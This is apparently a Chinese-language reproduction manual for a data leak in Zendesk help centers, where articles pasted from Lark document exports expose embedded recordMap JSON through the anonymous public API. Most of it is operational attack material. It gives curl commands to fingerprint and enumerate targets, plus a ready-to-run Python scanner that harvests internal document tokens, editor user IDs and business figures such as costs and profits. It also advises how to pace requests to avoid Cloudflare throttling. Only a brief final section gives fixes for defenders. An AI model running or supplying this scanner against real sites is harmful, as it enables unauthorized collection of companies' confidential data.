# Zendesk 帮助中心文章正文残留飞书文档 recordMap —— 复现手册

## 前置条件
- 目标使用 Zendesk 作为帮助中心（support./help. 子域常见）。
- 文章正文由「飞书(Lark)文档整页导出 HTML」直接粘贴而来，未被二次清理。
- 文章已发布（draft=false）。**draft 不影响本漏洞**：泄露发生在已发布文章上，不是草稿没清。
- 无需任何凭据：Zendesk Help Center 公开 API 匿名可读。

## 指纹
```bash
curl -sk -I "https://TARGET/" | grep -i 'zendesk'
# 或直接
curl -sk -o /dev/null -w '%{http_code} %{redirect_url}\n' \
  "https://TARGET/api/v2/help_center/articles.json"
# 命中：301 → /api/v2/help_center/<locale>/articles.json
```

## 手工验证（三步）
```bash
T=support.example.com

# ① 枚举全部已发布文章（-L 必带：301 跳 locale 路径）
curl -sk --noproxy '*' -L "https://$T/api/v2/help_center/articles.json?per_page=100" -o p1.json
jq -r '.count' p1.json
jq -r '.articles[] | [.id,.locale,.draft,.author_id] | @tsv' p1.json | head

# ② 取单篇正文，看是不是飞书导出件
curl -sk --noproxy '*' "https://$T/api/v2/help_center/articles/64001067259161.json" \
  | jq -r '.article.body' | head -c 800
# 命中特征：
# <div data-page-id="MAcidcontrol channelxGoWkSYxDTQujmi55pxf"
#      data-lark-html-role="root" data-docx-has-block-data="true">
# ... "recordMap":{ ... "doxjp..." ... "token":"SYKu...AbRhpZ" ... }

# ③ 全量筛出命中文章
jq -r '.articles[] | select(.body|test("recordMap|data-lark-html-role")) | .id' p1.json
```

## 一键扫描脚本
```python
#!/usr/bin/env python3
# zendesk_lark_recordmap_scan.py
# 用法: python3 zendesk_lark_recordmap_scan.py support.example.com
# 说明: 匿名枚举 Zendesk 公开帮助中心全部文章(含多语言/多分页),
#       筛出正文内嵌飞书 recordMap 的条目,并抽取内部块 ID / 表格 token /
#       编辑者用户 ID / 敏感文本节点。
import sys, json, re, time, urllib.request

T = sys.argv[1].rstrip('/')
UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64)"
DELAY = 3.5  # 串行 3.5s；CF 前置目标约 45 发后 TLS 拒绝

def get(url):
    req = urllib.request.Request(url, headers={"User-Agent": UA})
    with urllib.request.urlopen(req, timeout=30) as r:
        return r.read().decode("utf-8", "replace")

def fetch_all(locale_path):
    out, page = [], 1
    while True:
        url = (f"https://{T}/api/v2/help_center/{locale_path}/articles.json"
               f"?per_page=100&page={page}")
        try:
            js = json.loads(get(url))
        except Exception as e:
            print(f"[!] {url} -> {e}")
            break
        arts = js.get("articles", [])
        out += arts
        print(f"[*] {locale_path} page={page} got={len(arts)} total={len(out)} count={js.get('count')}")
        if len(arts) < 100:
            break
        page += 1
        time.sleep(DELAY)
    return out

def scan(arts):
    hits = []
    for a in arts:
        body = a.get("body") or ""
        if "recordMap" not in body and "data-lark-html-role" not in body:
            continue
        page_id = re.search(r'data-page-id="([^"]+)"', body)
        blocks = sorted(set(re.findall(r'"(dox[a-z0-9]+)"', body)))
        tokens = sorted(set(re.findall(r'"token":"([A-Za-z0-9_\-]{10,})"', body)))
        # recordMap 内的纯文本节点（飞书文本节点形如 {"text":"..."}）
        texts = re.findall(r'"text":"((?:[^"\\\\]|\\\\.)*)"', body)
        hits.append({
            "id": a["id"],
            "locale": a.get("locale"),
            "draft": a.get("draft"),
            "author_id": a.get("author_id"),   # 内部编辑者用户 id（数字）
            "page_id": page_id.group(1) if page_id else None,
            "block_ids": blocks[:10],
            "table_tokens": tokens[:5],
            "texts_sample": [t for t in texts[:60] if t.strip()],
        })
    return hits

def main():
    # 先拿 locale 列表；articles.json 会 301 到默认 locale，这里直接枚举常见 locale
    arts = []
    for loc in ["", "zh-cn", "en-us", "ko-kr", "vi", "ja"]:
        p = (loc + "/") if loc else ""
        arts += fetch_all(p)
        time.sleep(DELAY)
    # 去重
    seen, uniq = set(), []
    for a in arts:
        if a["id"] in seen:
            continue
        seen.add(a["id"]); uniq.append(a)

    hits = scan(uniq)
    print(f"\n[=] scanned={len(uniq)}  lark_recordmap_hits={len(hits)}")
    for h in hits:
        print(json.dumps(h, ensure_ascii=False))

if __name__ == "__main__":
    main()
```

## 判据
- `body` 中出现 `data-lark-html-role="root"` 或 `"recordMap"` 即命中。
- 若 `recordMap` 里能抽出：
  - `dox...` 形式的内部文档块 id（可反推文档规模/结构）；
  - `"token":"<base>`（飞书表格/文档 token）；
  - `"author":"<19 位数字>"` / 文章 `author_id`（内部编辑者用户 id）；
  - 业务文本节点（成本/毛利/净利润区间/未定稿日期）→ 泄露升级为业务情报。
- 全部内容匿名可读、`draft=false`，排除「草稿未清理」这一辩解。

## 常见失败原因
1. 忘了 `-L`：`/api/v2/help_center/articles.json` 会 301 到 `<locale>` 路径，不加 `-L` 只拿到空 301。
2. 只扫了默认 locale：译文（ko-kr/vi/en-us）里同样可能残留同一个导出件，必须逐 locale 枚举后按 id 去重。
3. 只看了渲染后的页面文本：导出件里的 `recordMap` 是 JSON，浏览器不渲染，肉眼看不到，必须看 API 返回的 `body` 原文。
4. `per_page` 上限 100：count 大于 100 时必须翻页，否则漏掉大部分文章。
5. 被 CF 限速：约 45 发后出现 TLS 层拒绝/连接重置，串行间隔 ≥3–5s；不要并发、不要上代理池狂刷。
6. 用了本机 HTTP 代理导致结论污染：curl 加 `--noproxy '*'`。

## 修复建议（给防守方）
- Zendesk 文章入库前用 HTML 清洗，剥离 `data-lark-*` 属性与内联 `recordMap`/`<script>` JSON。
- 帮助中心公开 API 关闭 `body` 直出或做字段白名单。
